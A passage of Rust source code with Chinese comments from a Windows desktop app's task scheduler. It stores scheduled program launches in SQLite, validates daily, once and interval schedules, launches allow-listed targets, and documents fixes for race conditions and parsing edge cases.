    // 再过一次 `validate_exe_target`，`" C:\\Windows\\notepad.exe"` 连"绝对路径"这一关
    // 都过不了 ⇒ 永久 `Refused`（不是"此刻读不到"那一类），这条任务从此再也不试第二次。
    let target_path = target_path.trim();
    let args = args.trim();
    let schedule_time = schedule_time.trim();
    let conn = open().map_err(|e| anyhow::anyhow!("打开调度库失败: {e}"))?;
    conn.execute(
        "INSERT INTO scheduled_tasks
         (name, target_path, args, schedule_type, schedule_time, enabled, created_at)
         VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7)",
        rusqlite::params![
            name,
            target_path,
            args,
            schedule_type,
            schedule_time,
            if enabled { 1 } else { 0 },
            created
        ],
    )
    .map_err(|e| anyhow::anyhow!("写入定时任务失败: {e}"))?;
    Ok(conn.last_insert_rowid())
}

/// 更新任务（None 字段保持原值）；失败时给出可直接显示的原因。
pub fn update_task(
    id: i64,
    name: Option<&str>,
    target_path: Option<&str>,
    args: Option<&str>,
    schedule_type: Option<&str>,
    schedule_time: Option<&str>,
    enabled: Option<bool>,
) -> anyhow::Result<()> {
    // 读取当前值。**刻意不读 `last_run`**：这一行过去把它读回来再原样写回，
    // 而调度线程可能在 SELECT 与 UPDATE 之间刚好执行并写好新的锚 —— 写回旧值
    // 就把"今天已经跑过"抹掉，30 秒后同一分钟再启动一次。现在更新语句只在
    // **调度时刻真的变了**时把 `last_run` 置空，其余情况碰都不碰。
    let conn = open()?;
    let existing = match conn.query_row(
        "SELECT name, target_path, args, schedule_type, schedule_time, enabled FROM scheduled_tasks WHERE id=?1",
        [id],
        |r| {
            Ok((
                r.get::<_, String>(0)?,
                r.get::<_, String>(1)?,
                r.get::<_, Option<String>>(2)?.unwrap_or_default(),
                r.get::<_, String>(3)?,
                r.get::<_, String>(4)?,
                r.get::<_, i64>(5)?,
            ))
        },
    ) {
        Ok(v) => v,
        Err(rusqlite::Error::QueryReturnedNoRows) => {
            anyhow::bail!("定时任务不存在（id={id}）");
        }
        Err(e) => {
            let e = anyhow::anyhow!("读取定时任务失败（id={id}）: {e}");
            tracing::warn!("更新定时任务失败: {e}");
            return Err(e);
        }
    };
    let new_name = name.unwrap_or(&existing.0).to_string();
    let new_target = target_path.unwrap_or(&existing.1).trim().to_string();
    // 目标**真的换了**才重新校验。原先判的是"调用方传了 target_path"，而这个函数唯一
    // 的调用方（插件页 scheduler_update，见 host.rs 的七参数绑定）永远把整条记录原样
    // 传回来 —— 于是程序被卸载或移走之后，这条任务连名字和时刻都改不动（想改也过不了
    // 目标那道闸）。传回来的就是库里存的那一条 ⇒ 没人改目标，不该拿库外的变化惩罚他。
    // 比较要拿**两边都 trim 过**的做：库里那条若是历史脏行（带空格），这次编辑只是把
    // 空格规范化掉，不该顺手重新校验 —— 规范化不等于"换了个程序"。
    if target_path.is_some() && new_target != existing.1.trim() {
        if let Err(e) = validate_task_target(&new_target) {
            tracing::warn!("更新定时任务被拒绝（id={id}）: {e}");
            return Err(e);
        }
    }
    let new_args = args.unwrap_or(&existing.2).trim().to_string();
    // 与目标那一半同理：调用方把整条记录原样传回来，没改参数就不该拿库外/旧数据重新判
    // 一次 —— Python 时代迁来的 `-n` 这类历史参数会让"只改个名字/时刻"永远失败。
    if args.is_some() && new_args != existing.2.trim() {
        if let Err(e) = validate_task_args(&new_args) {
            tracing::warn!("更新定时任务被拒绝（id={id}）: {e}");
            return Err(e);
        }
    }
    let new_type = schedule_type.unwrap_or(&existing.3).to_string();
    // 入库一律写 trim 过的串（与 `add_task` 同一半）：`validate_schedule` 判的是 trim
    // 之后的值，写原样字符串就会留下 `"2026-12-01 10:00 "` 这种"校验通过、执行期永远
    // 解析失败、还一行日志都没有"的记录。
    let new_time = schedule_time.unwrap_or(&existing.4).trim().to_string();
    let new_enabled = enabled.unwrap_or(existing.5 != 0);

    // 调度必须按**合并后的整对**校验：只改 type（daily→once）而 time 还是 "09:00"
    // 时，两个字段各自看着都没问题，落库后却是一条永远不该执行的记录。
    let (ok, msg) = validate_schedule(&new_type, &new_time);
    if !ok {
        let e = anyhow::anyhow!("调度配置无效（{msg}）");
        tracing::warn!("更新定时任务被拒绝（id={id}）: {e}");
        return Err(e);
    }

    // 只有**调度时刻真的变了**才重置 last_run。原来判的是"调用方传了 schedule_time"，
    // 而插件侧的 scheduler_update 永远把整条记录原样传回来（host.rs 的绑定是七个参数
    // 一起给），于是改个名字、补一条白名单都会把 last_run 清空 —— 一条 09:00 的任务
    // 在 14:00 被编辑过一次，30 秒内就把那个程序又启动了一遍。
    // 比较也要按 trim 后的做：一条历史脏行 `"09:00 "` 被规范化成 `"09:00"` 不算
    // "改了调度时刻"，否则这次编辑会顺手清空 last_run、当天多启动一次。
    let schedule_changed = new_type != existing.3 || new_time != existing.4.trim();
    // 目标/参数/调度任一真的改了，上一条 `last_error` 就不再描述这条任务：
    // 用户已经按那句话把配置改对了，面板不能继续说「上次没启动成功」，更不能
    // 顶着「调度配置解不开，永远不会执行」等到下一个触发时刻（daily 可能是明天）。
    // 与 `last_run` 同一把尺子：只认**合并后**的值变化，插件把整条记录原样传回来不算。
    let config_changed = new_target != existing.1.trim()
        || new_args != existing.2.trim()
        || new_type != existing.3
        || new_time != existing.4.trim();

    conn.execute(
        "UPDATE scheduled_tasks SET name=?1, target_path=?2, args=?3, schedule_type=?4, \
         schedule_time=?5, enabled=?6, \
         last_run = CASE WHEN ?7 THEN NULL ELSE last_run END WHERE id=?8",
        rusqlite::params![
            new_name,
            new_target,
            new_args,
            new_type,
            new_time,
            if new_enabled { 1 } else { 0 },
            schedule_changed,
            id
        ],
    )?;
    if config_changed {
        // 单独一条、失败只记日志：老库补列失败时主更新仍要成功（读侧已有同样的兜底）。
        if let Err(e) = conn.execute(
            "UPDATE scheduled_tasks SET last_error=NULL WHERE id=?1",
            [id],
        ) {
            tracing::warn!("定时任务 #{id} 的配置已改，但清掉上次失败原因失败: {e}");
        }
    }
    Ok(())
}

/// 删除任务。
///
/// `Ok(false)` 只在"库里确实没有这一条"时返回；库打不开 / 查询出错走 `Err`。
/// 这两件原先都返回 `false`，于是插件页对着一条**存在**的任务报"任务 #N 不存在"
/// （GUI 开着、库被它的写事务占满时就会这样），用户以为任务已经没了。
pub fn delete_task(id: i64) -> anyhow::Result<bool> {
    let conn = open().map_err(|e| anyhow::anyhow!("打开定时任务库失败: {e}"))?;
    conn.execute("DELETE FROM scheduled_tasks WHERE id=?1", [id])
        .map(|n| n > 0)
        .map_err(|e| anyhow::anyhow!("删除任务 #{id} 失败: {e}"))
}

/// 启用/禁用任务。
///
/// 契约与 [`delete_task`] 一致：`Ok(false)` 只在"库里确实没有这一条"时返回，
/// 库打不开 / UPDATE 失败走 `Err`。以前这里是 `let _ = ...` 且**什么都不返回**，
/// 于是宿主只能回 `Ok`：库被 GUI 的写事务占满时，插件页对着一条**存在**的任务
/// 报"已启用"而配置一个字没改（同一族的 `scheduler_delete`、插件「停用」都修过了，
/// 这是剩下的那条腿）。
pub fn toggle_task(id: i64, enabled: bool) -> anyhow::Result<bool> {
    let conn = open().map_err(|e| anyhow::anyhow!("打开定时任务库失败: {e}"))?;
    conn.execute(
        "UPDATE scheduled_tasks SET enabled=?1 WHERE id=?2",
        rusqlite::params![if enabled { 1 } else { 0 }, id],
    )
    .map(|n| n > 0)
    .map_err(|e| anyhow::anyhow!("更新任务 #{id} 的启用状态失败: {e}"))
}

/// 读任务时要点名的列，**顺序就是 [`get_all_tasks`] 里 `r.get(0..9)` 的顺序**。
///
/// 原先这里写 `SELECT *` 再按下标取 ⇒ 列序由建表时决定，而那份库可能是 Python 时代
/// 整份复制进来的（见 `migration.rs` 的 `AUX_DBS`，建表是 `CREATE TABLE IF NOT EXISTS`，
/// 老表原样留着）。同族的 `accounting::EXPENSE_COLS` 与 `pomodoro::SESSION_COLS` 已经
/// 因为同一个理由点过名，症状与修法一字不差：列序一错位，类型对不上的整行被丢掉
/// （任务凭空消失），类型碰巧能读的则把时间读成路径（永久拒绝启动）。
/// 写侧本来就点名这几列，所以点名不引入新的失败形态（`last_error` 由 `init_db` 补列）。
const TASK_COLS_BASE: &str = "id, name, target_path, args, schedule_type, schedule_time, \
                              enabled, last_run, created_at";
const TASK_COLS: &str = "id, name, target_path, args, schedule_type, schedule_time, \
                         enabled, last_run, created_at, last_error";

/// 只看清单的那一位：调度循环与既有用例用。
///
/// ⚠ 缺读的原因在这一位里被丢掉，所以**界面别用它** —— 要用 [`all_tasks_read`]。
pub fn get_all_tasks() -> Vec<ScheduledTask> {
    all_tasks_read().0
}

/// 获取所有任务，并把「这一轮有没有缺读」一起交回去。
///
/// 第二个返回值：空串 = 从打开库到每一行解码都读上了；非空 = 上面那份清单**不完整**，
/// 缺了几条、为什么缺都写在里面。
///
/// 为什么要有这一位：三条失败分支各自 `tracing::error!` 后 `return Vec::new()`，
/// 解不出来的行也只进日志 ⇒ 插件页把「库读不动」渲染成「他一条任务都没建过」，
/// 而定时任务真的不再触发时屏上一字不提（文件日志层还常常是关着的）。
/// 日志那一条路保留，这一位是给屏上用的：同族的番茄钟（`pomodoro::today_summary`
/// 与 `pomodoro::get_recent_sessions`）已经按同一个形状把原因交到了面板上。
pub fn all_tasks_read() -> (Vec<ScheduledTask>, String) {
    let conn = match open() {
        Ok(c) => c,
        Err(e) => {
            tracing::error!("定时任务读不出来（打开库失败），本次按空列表处理: {e}");
            return (
                Vec::new(),
                format!("任务清单一条都没读出来（库打不开：{e}）"),
            );
        }
    };
    // 列在就读带原因的清单；补不上（如只读库）就退回旧九列，别为了一列把整张表
    // 判成"读不出来"。
    let error_col = match ensure_last_error_column(&conn) {
        Ok(()) => true,
        Err(e) => {
            tracing::warn!("定时任务表没有 last_error 列且补不上（{e}），这一轮不显示失败原因");
            false
        }
    };
    let cols = if error_col { TASK_COLS } else { TASK_COLS_BASE };
    let mut stmt = match conn.prepare(&format!("SELECT {cols} FROM scheduled_tasks ORDER BY id")) {
        Ok(s) => s,
        Err(e) => {
            tracing::error!("定时任务读不出来（查询准备失败），本次按空列表处理: {e}");
            return (
                Vec::new(),
                format!("任务清单一条都没读出来（查询准备失败：{e}）"),
            );
        }
    };
    let result = stmt.query_map([], move |r| {
        // args 在 schema 里可空（Python 版遗留库、backup/ 还原、手改都会留下 NULL），
        // 读成 Option 再兜底。原来读成非 Option 的 String，NULL 行会解码失败，
        // 又被下面的 flatten() 静默丢掉 —— 那条任务连一条日志都没有就再也不触发。
        let id: i64 = r.get(0)?;
        Ok(ScheduledTask {
            id,
            name: r.get(1)?,
            target_path: r.get(2)?,
            args: r.get::<_, Option<String>>(3)?.unwrap_or_default(),
            schedule_type: r.get(4)?,
            schedule_time: r.get(5)?,
            enabled: r.get::<_, i64>(6)? != 0,
            last_run: r.get(7)?,
            created_at: r.get(8)?,
            last_error: if error_col {
                r.get::<_, Option<String>>(9)?
            } else {
                None
            },
        })
    });
    let mut out: Vec<ScheduledTask> = Vec::new();
    let mut dropped: Vec<String> = Vec::new();
    match result {
        Ok(rows) => {
            for row in rows {
                match row {
                    Ok(t) => out.push(t),
                    Err(e) => dropped.push(e.to_string()),
                }
            }
        }
        Err(e) => {
            tracing::error!("定时任务读不出来（查询失败），本次按空列表处理: {e}");
            return (
                Vec::new(),
                format!("任务清单一条都没读出来（查询失败：{e}）"),
            );
        }
    }
    // 逐行报错而不是整体吞掉：rusqlite 的错误串带列号与列名（如
    // `InvalidColumnType(3, "args", Null)`），够定位是哪一条、哪一列。
    for d in &dropped {
        tracing::error!(
            "定时任务有一行解不出来，已跳过（这条不会参与调度，请在插件页删掉重建）: {d}"
        );
    }
    let gap = if dropped.is_empty() {
        String::new()
    } else {
        format!(
            "有 {} 行任务读不出来（第一个原因：{}），它们不参与调度，请在插件页删掉重建",
            dropped.len(),
            dropped.first().map(|s| s.as_str()).unwrap_or("没带上原因")
        )
    };
    (out, gap)
}

/// [`parse_interval_checked`] 解不开时的分别，与 [`ClockErr`] 同一口径：
/// 屏上那句要能指出败在哪一步，而不是把所有败法都念成「格式应为 …」。
#[derive(Debug, PartialEq, Eq)]
enum IntervalErr {
    /// 不是「HH:MM-HH:MM|分钟数」这个形状（缺 `|`、缺 `-`、某一段多了截）
    NotShape,
    /// 形状对，但开始时刻那一段不是合法时钟
    StartClock(ClockErr),
    /// 形状对，但结束时刻那一段不是合法时钟
    EndClock(ClockErr),
    /// 形状对，但结束时刻早于开始时刻：这一档不认跨午夜的窗口
    EndBeforeStart,
    /// 形状对，但竖线后面不是纯十进制数字
    NotMinutes,
    /// 数字解得出来，但不是正数
    MinutesNotPositive,
}

/// 一个时钟位错法的说法，daily 与 interval 两个臂共用（同一条规则只写一遍）。
///
/// `subject` 说的是"哪一段时钟"：daily 传「每日定时」，interval 传「间隔执行的开始
/// 时刻」这一类。形状不对的那句不带"超出范围"字样，免得用户去改一个根本不成立的数字。
fn clock_err_hint(subject: &str, e: ClockErr) -> String {
    match e {
        ClockErr::NotClock => format!("{subject}格式应为 HH:MM"),
        ClockErr::HourOut => format!("{subject}的小时要在 00~23 之间"),
        ClockErr::MinuteOut => format!("{subject}的分钟要在 00~59 之间"),
    }
}

/// [`IntervalErr`] 的一句话说法，给面板与日志共用。
fn interval_err_hint(e: IntervalErr) -> String {
    match e {
        IntervalErr::NotShape => {
            "间隔执行格式应为 HH:MM-HH:MM|分钟数（开始、结束各一段，竖线后是分钟）".into()
        }
        IntervalErr::StartClock(c) => clock_err_hint("间隔执行的开始时刻", c),
        IntervalErr::EndClock(c) => clock_err_hint("间隔执行的结束时刻", c),
        IntervalErr::EndBeforeStart => {
            "间隔执行的结束时刻早于开始时刻，这一档不认跨午夜的窗口（要拆成两段写）".into()
        }
        IntervalErr::NotMinutes => "间隔执行竖线后面的分钟数得是纯数字".into(),
        IntervalErr::MinutesNotPositive => "间隔执行的分钟数要大于 0".into(),
    }
}

/// 解析 interval 格式 'HH:MM-HH:MM|N'，返回 (start_min, end_min, interval)；
/// 失败时说明败在哪一步（见 [`IntervalErr`]）。
fn parse_interval_checked(s: &str) -> Result<(i64, i64, i64), IntervalErr> {
    let (time_part, n_part) = s.split_once('|').ok_or(IntervalErr::NotShape)?;
    let (start_str, end_str) = time_part.split_once('-').ok_or(IntervalErr::NotShape)?;
    // 两个时刻走的是与 daily 同一个解析器。原来这里另写了一份闭包，而且那份
    // **不 trim**（外层 `parse_hhmm_checked` trim 了）：于是 `validate_schedule` 先 trim 后判
    // 通过、入库的却是带空格的 `" 07:00-23:00|30"`，这里解析成 None ⇒
    // `should_run` 永远 false —— 一条看着合法、实际永不执行、也一行日志都没有的任务。
    let start = parse_hhmm_checked(start_str.trim()).map_err(IntervalErr::StartClock)?;
    let end = parse_hhmm_checked(end_str.trim()).map_err(IntervalErr::EndClock)?;
    if end < start {
        return Err(IntervalErr::EndBeforeStart);
    }
    let interval = digits_only(n_part.trim()).ok_or(IntervalErr::NotMinutes)?;
    if interval <= 0 {
        return Err(IntervalErr::MinutesNotPositive);
    }
    Ok((start, end, interval))
}

/// 只要结论、不要说法的调用点（退避窗口、既有判据）用的那层包装。
fn parse_interval(s: &str) -> Option<(i64, i64, i64)> {
    parse_interval_checked(s).ok()
}

/// [`parse_hhmm_checked`] 解不开时的三种分别，让校验侧能说清败在哪一步。
#[derive(Debug, PartialEq, Eq)]
enum ClockErr {
    /// 不是「数字:数字」这个形状（缺冒号、多了段、带符号、非数字、位数超过两位）
    NotClock,
    /// 形状对，但小时越过 23
    HourOut,
    /// 形状对，但分钟越过 59
    MinuteOut,
}

/// 解析 'HH:MM' 为「当日第几分钟」，失败时说明败在哪一步。
///
/// 刻意不写成 `parse().unwrap_or(0)`：那种写法下 `"abc:xyz"` 等于 00:00，而
/// daily 的判定是 `now_min >= target_min`，于是"非法时间"实际含义是"任何时刻都该跑"，
/// 任务一入库就立刻启动目标程序。`"25:00"` 反过来永远跑不了。两种都比拒绝更糟。
///
/// 原先校验侧（`validate_schedule` 的 daily 臂）自己另数了一遍冒号，与这里不是同一把
/// 尺子：`"abc:00"` 在面板上被报成「时间超出范围」，用户去改一个根本不成立的数字。
fn parse_hhmm_checked(s: &str) -> Result<i64, ClockErr> {
    let (h, m) = s.split_once(':').ok_or(ClockErr::NotClock)?;
    let h = parse_clock_number(h.trim()).ok_or(ClockErr::NotClock)?;
    let m = parse_clock_number(m.trim()).ok_or(ClockErr::NotClock)?;
    if !(0..=23).contains(&h) {
        return Err(ClockErr::HourOut);
    }
    if !(0..=59).contains(&m) {
        return Err(ClockErr::MinuteOut);
    }
    Ok(h * 60 + m)
}

/// 只认纯十进制（`+9`、`-0`、空白、任何非数字字符都是 None），溢出也 None。
///
/// 加这一层是因为 `"-0".parse::<i64>()` 是 `Ok(0)`、`"+9"` 是 `Ok(9)`：于是
/// `"-0:00"` 一路通过校验、存进库、被判成 00:00 —— 而 daily 的判据是
/// `now_min >= target_min`，"非法时间"就又变成"任何时刻都该跑"，任务落库后
/// 30 秒内启动目标程序（`parse_hhmm_checked` 头那段防的是同一件事，只是从符号这个门进来）。
/// 那句"原样交下来"说的是旧 WebView 面板的时刻输入框（`el.value` 直接交下来，手抖多带一个
/// `-` 就进得来）；那一屏随前端删了之后，今天走到这条校验的是插件那边（`host.rs` 点
/// `validate_schedule`）与 core 自己的 add_task / update_task。
fn digits_only(s: &str) -> Option<i64> {
    if s.is_empty() || !s.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    s.parse().ok()
}

/// 时钟位（时 / 分）用的数字：纯十进制且最多两位。
///
/// 分钟**间隔**不这走这条：`07:00-23:00|120`、`|1440` 都是正当写法，
/// 那里只要求"纯十进制 + > 0"（见 `parse_interval`）。
fn parse_clock_number(s: &str) -> Option<i64> {
    if s.len() > 2 {
        return None;
    }
    digits_only(s)
}

/// 判断任务是否应执行（镜像 `_should_run`）。
/// 一次判定的结论。`Wait` 与 `BadConfig` 的分别是给日志用的：前者是正常的"还没到点"，
/// 后者是"这条任务永远不会到点"（配置根本解不开）。
#[derive(Debug)]
enum RunDecision {
    Run,
    Wait,
    BadConfig(String),
}

/// [`should_run`] 的判定过程。拆成两层的理由：原先四个"解不开"的臂都只
/// `return false`、一行日志都没有 —— 用户想知道"为什么这条任务从来不跑"只能翻源码。
fn run_check(t: &ScheduledTask, now: &chrono::DateTime<Local>) -> RunDecision {
    if !t.enabled {
        return RunDecision::Wait;
    }
    let now_min = now.hour() as i64 * 60 + now.minute() as i64;
    let last_run = t.last_run.as_deref();

    match t.schedule_type.as_str() {
        "daily" => {
            // 格式 HH:MM
            let target_min = match parse_hhmm_checked(&t.schedule_time) {
                Ok(v) => v,
                Err(e) => {
                    return RunDecision::BadConfig(format!(
                        "daily 的时刻「{}」读不出：{}",
                        t.schedule_time,
                        clock_err_hint("该时刻", e)
                    ))
                }
            };
            if now_min < target_min {
                return RunDecision::Wait;
            }
            match last_run {
                Some(lr) => {
                    // 今天（或"比今天还晚"的那一次）已执行过则不重复。
                    //
                    // 判据原来是 `== now.date_naive()`，那把时钟**往回**跨过午夜这件事
                    // 变成放行器：任务在 10-02 09:00 跑过，随后时钟被调回 10-01 23:30
                    // （NTP 校正、手工对表、向东跨时区），`10-02 != 10-01` ⇒ 判定为
                    // "今天还没跑"，于是所有 daily 任务在回拨后的那一刻一起启动一遍；
                    // 而这一遍又把 `last_run` 盖成 10-01 23:30，等时钟真的走到 10-02
                    // 又会再启动一次 —— 一次回拨换来两次弹出。
                    // 与同文件 `interval` 那一支（用 `<` 放行、往回跳时算出负数于是闭嘴）
                    // 以及 `effective_last_run` 取两个戳里**较晚**的那个是同一个口径：
                    // 戳记只会来自过去，来自"未来"的那次一定已经跑过了。
                    if let Ok(lr_dt) = NaiveDateTime::parse_from_str(lr, "%Y-%m-%d %H:%M:%S") {
                        if lr_dt.date() >= now.date_naive() {
                            return RunDecision::Wait;
                        }
                    }
                    RunDecision::Run
                }
                None => RunDecision::Run,
            }
        }
        "once" => {
            // 格式 YYYY-MM-DD HH:MM
            let target = match NaiveDateTime::parse_from_str(&t.schedule_time, "%Y-%m-%d %H:%M") {
                Ok(dt) => dt,
                Err(_) => {
                    return RunDecision::BadConfig(format!(
                        "once 的时刻「{}」不是 YYYY-MM-DD HH:MM",
                        t.schedule_time
                    ))
                }
            };
            if now.naive_local() < target {
                return RunDecision::Wait;
            }
            match last_run {
                None => RunDecision::Run,
                Some(lr) => {
                    // 到点之后只问一句：这条跑过没有。判据原来是 `last_run.is_none()` ⇒ Run、
                    // 否则 Wait —— 库里那格写着「不是时间」时它既不启动、也一行日志都没有，
                    // 而同一个坏戳在 daily/interval 两支是按「没跑过」重新放行。
                    // 这里刻意不跟着重跑：once 的语义是一辈子只启一次，程序多弹一遍比不弹
                    // 更糟；要补的只是"为什么它永远不跑"这一句。
                    match NaiveDateTime::parse_from_str(lr, "%Y-%m-%d %H:%M:%S") {
                        Ok(_) => RunDecision::Wait,
                        Err(e) => RunDecision::BadConfig(format!(
                            "once 记录的上次执行时刻「{lr}」不是 YYYY-MM-DD HH:MM:SS（{e}）：\
                             按已经跑过处理，不再启动"
                        )),
                    }
                }
            }
        }
        "interval" => {
            let (start_min, end_min, interval) = match parse_interval_checked(&t.schedule_time) {
                Ok(v) => v,
                Err(e) => {
                    return RunDecision::BadConfig(format!(
                        "interval 的时刻「{}」读不出：{}",
                        t.schedule_time,
                        interval_err_hint(e)
                    ))
                }
            };
            if now_min < start_min || now_min > end_min {
                return RunDecision::Wait;
            }
            match last_run {
                None => RunDecision::Run,
                Some(lr) => {
                    if let Ok(lr_dt) = NaiveDateTime::parse_from_str(lr, "%Y-%m-%d %H:%M:%S") {
                        if lr_dt.date() < now.date_naive() {
                            return RunDecision::Run;
                        }
                        // 同一天：检查间隔
                        let elapsed = now.naive_local().signed_duration_since(lr_dt).num_minutes();
                        if elapsed >= interval {
                            RunDecision::Run
                        } else {
                            RunDecision::Wait
                        }
                    } else {
                        RunDecision::Run
                    }
                }
            }
        }
        other => RunDecision::BadConfig(format!("调度类型「{other}」不是 daily/once/interval")),
    }
}

/// 一次启动尝试的结果。
///
/// 刻意分三态。原来 `execute_task` 返回 `Option<String>`，把"目标为空 / 被白名单拒绝"
/// （重试多少次都不会变好）与 `CreateProcess` 失败（休眠的 USB 盘、杀软首扫这类
/// **瞬时**问题）并成一件 —— 调用方拿不到这个区分，就只能对所有失败用同一套退避，
/// 于是"该再试的不再试、不该再试的每 30 秒试一次"两头都错。
#[derive(Debug)]
enum LaunchOutcome {
    /// 真的启动起来了，带回填 `last_run` 的时刻
    Fired(String),
    /// 永久拒绝：目标为空或不在白名单里
    Refused(String),
    /// 瞬时失败：目标此刻读不到，或进程创建本身没成功
    Transient(String),
}

fn record_fired_if_current(t: &ScheduledTask, at: &str) -> anyhow::Result<bool> {
    let conn = open().map_err(|e| anyhow::anyhow!("打开定时任务库失败: {e}"))?;
    let changed = conn
        .execute(
            "UPDATE scheduled_tasks SET last_run=?1 WHERE id=?2 AND target_path=?3 \
             AND COALESCE(args,'')=?4 AND schedule_type=?5 AND schedule_time=?6",
            rusqlite::params![
                at,
                t.id,
                t.target_path,
                t.args,
                t.schedule_type,
                t.schedule_time
            ],
        )
        .map_err(|e| anyhow::anyhow!("写定时任务 last_run 失败: {e}"))?;
    Ok(changed > 0)
}

/// 本轮快照里的这条任务**此刻**还能不能启动。
///
/// 调度循环先一次性取快照，再逐条判断、逐条启动；中间可能隔着前几条的目标校验
/// （`validate_task_target` 要读文件/解快捷方式）。用户在这个窗口里删掉或停用任务，
/// 旧快照仍会走到 `execute_task` —— 回写那一侧有 [`record_fired_if_current`] 挡着，
/// 但程序已经弹出去了。启动前按主键再问一次：行还在、仍启用、配置指纹没变。
///
/// 读库失败按"不启动"处理：这一刻无法确认用户意图，宁可晚 30 秒再试。
fn still_launchable(t: &ScheduledTask) -> bool {
    let Ok(conn) = open() else {
        return false;
    };
    match conn.query_row(
        "SELECT 1 FROM scheduled_tasks WHERE id=?1 AND enabled=1 AND target_path=?2 \
         AND COALESCE(args,'')=?3 AND schedule_type=?4 AND schedule_time=?5",
        rusqlite::params![
            t.id,
            t.target_path,
            t.args,
            t.schedule_type,
            t.schedule_time
        ],
        |_| Ok(()),
    ) {
        Ok(()) => true,
        Err(rusqlite::Error::QueryReturnedNoRows) => false,
        Err(e) => {
            tracing::warn!("定时任务 #{} 启动前复核读不出来，本轮不启动: {e}", t.id);
            false
        }
    }
}

/// 执行任务（启动目标程序，DETACHED_PROCESS）。
///
/// 只有 [`LaunchOutcome::Fired`] 意味着"这次真的启动了"；两个失败臂都无时刻。
/// 调用方（调度循环）按三态决定退避策略，见 [`check_loop`]。
fn execute_task(t: &ScheduledTask) -> LaunchOutcome {
    if t.target_path.is_empty() {
        return LaunchOutcome::Refused("目标路径为空".into());
    }
    // 先解析、再校验**解析出来的那个路径**，最后启动同一个路径 —— 见
    // [`approved_launch_target`]。
    let exe = match approved_launch_target(&t.target_path, &t.args) {
        Ok(p) => p,
        Err(e) => {
            // 这一支原先一律 `Refused`：一次瞬时 IO（休眠的 USB 盘、杀软首扫、网络盘
            // 开机没就绪）就让这条任务在整个进程生命周期里不再尝试 —— 而本文件
            // `LAUNCH_FAILURE_BACKOFF_AFTER` 的注释早就把这些情形写成"瞬时"。
            // 按错误类型分派（见 `TargetCurrentlyUnavailable`）。
            if e.downcast_ref::<TargetCurrentlyUnavailable>().is_some() {
                tracing::warn!(
                    "定时任务这次量不到目标（按瞬时处理，本时段内还会再试）: {} — {e}",
                    t.name
                );
                return LaunchOutcome::Transient(e.to_string());
            }
            tracing::warn!("定时任务被拒绝执行（{}）: {e}", t.name);
            return LaunchOutcome::Refused(e.to_string());
        }
    };
    let mut cmd = std::process::Command::new(&exe);
    if !t.args.is_empty() {
        // 与校验用的是同一个切分器：校验的是「带空格的一个路径」，启动时也必须
        // 把它当成一个 argv 传下去（Rust 会自己加引号）。
        for arg in split_args(&t.args) {
            cmd.arg(arg);
        }
    }
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        cmd.creation_flags(0x00000008); // DETACHED_PROCESS
    }
    match cmd.spawn() {
        Ok(_) => {
            tracing::info!("定时任务已执行: {} -> {}", t.name, exe.display());
            let now_str = Local::now().format("%Y-%m-%d %H:%M:%S").to_string();
            // 写库失败也必须把"这次已经启动过"带回去。原来这里 `let _ =` 吞掉错误：
            // 库里 last_run 还是空 → 30 秒后 `should_run` 又说该跑 → 程序一遍遍地开，
            // 表现是"我设的定时任务弹了一窗口"。（库 BUSY 超过 15 秒、表不可用时就会这样。）
            match record_fired_if_current(t, &now_str) {
                Ok(true) => {}
                Ok(false) => tracing::info!(
                    "定时任务已启动，但任务配置在启动后被修改或删除，丢弃旧快照的 last_run 回写"
                ),
                Err(e) => tracing::error!(
                    "定时任务已启动，但 last_run 没写进库（本进程内先记着，不会再启一次）: {e}"
                ),
            }
            LaunchOutcome::Fired(now_str)
        }
        Err(e) => {
            tracing::error!("定时任务执行失败: {} -> {}: {e}", t.name, exe.display());
            LaunchOutcome::Transient(e.to_string())
        }
    }
}

/// 调度线程的检查间隔。
const CHECK_INTERVAL_MS: u64 = 30_000;

/// 同一个调度窗口内连续启动失败到这个次数就退到**下一个窗口**再试。
///
/// 留三次而不是立刻放弃：目标在休眠的 USB 盘上、被杀软扫第一个瞬间这类**瞬时**失败
/// 下一轮（30 秒后）多半就好了。烧满三次就在本窗口内停手：这类任务原来每 30 秒重试
/// 一次、每次一条 error，一天两万八千条，而且真的哪天忽然能启动就会在一个谁也没
/// 预期的时刻弹出来。
/// 刻意**不**写 `last_run`：那字段的语义是"执行过了"，插件页会把它显示成"上次执行"，
/// 拿一次失败的尝试去填等于对用户撒谎。
const LAUNCH_FAILURE_BACKOFF_AFTER: u32 = 3;

/// 一条任务的退避状态（只在进程内，重启即清零）。
#[derive(Debug)]
struct Backoff {
    /// 本窗口内已经烧掉的次数
    count: u32,
    /// 这份计数属于哪个调度窗口（见 [`backoff_window`]）
    window: String,
    /// 计数建立时这条任务的配置指纹（见 [`task_stamp`]）
    stamp: String,
    /// 被**永久**拒绝（目标为空/白名单外）：跨窗口也不重试，直到配置改动
    given_up: bool,
}

/// 配置指纹：目标、参数、调度类型、调度时刻里任何一样变了，老的失败计数与老的
/// "永久拒绝"判定就都不算数（用户在插件页改正了目标，就该重新试一次）。
/// `\u{1}` 作分隔符：路径与参数里不可能出现该字符，拼接不会与另一条配置撞车。
fn task_stamp(t: &ScheduledTask) -> String {
    format!(
        "{}\u{1}{}\u{1}{}\u{1}{}",
        t.target_path, t.args, t.schedule_type, t.schedule_time
    )
}

/// 这条任务此刻所处的调度窗口 —— 退避按窗口复位，粒度与 [`should_run`] 的判定对齐：
/// - `interval`：`"YYYY-MM-DD#第n步"`，一个 interval 步就是一个时段
/// - `daily` / `once` / 其余：日历日（"下一个时段" = 明天）
fn backoff_window(t: &ScheduledTask, now: &chrono::DateTime<Local>) -> String {
    let day = now.format("%Y-%m-%d").to_string();
    if t.schedule_type == "interval" {
        if let Some((start_min, _end_min, interval)) = parse_interval(&t.schedule_time) {
            let now_min = now.hour() as i64 * 60 + now.minute() as i64;
            let slot = (now_min - start_min).max(0) / interval.max(1);
            return format!("{day}#{slot}");
        }
    }
    day
}

/// 这一轮该不该跳过这条任务。窗口换了、配置改了都算重新武装。
fn in_backoff(seen: Option<&Backoff>, window: &str, stamp: &str) -> bool {
    match seen {
        None => false,
        Some(b) if b.stamp != stamp => false,
        Some(b) if b.given_up => true,
        Some(b) => b.count >= LAUNCH_FAILURE_BACKOFF_AFTER && b.window == window,
    }
}

/// 库里那次与本轮兜底记忆里取更新的一个（时间串是 `%Y-%m-%d %H:%M:%S`，定长，
/// 字典序即时间序）。
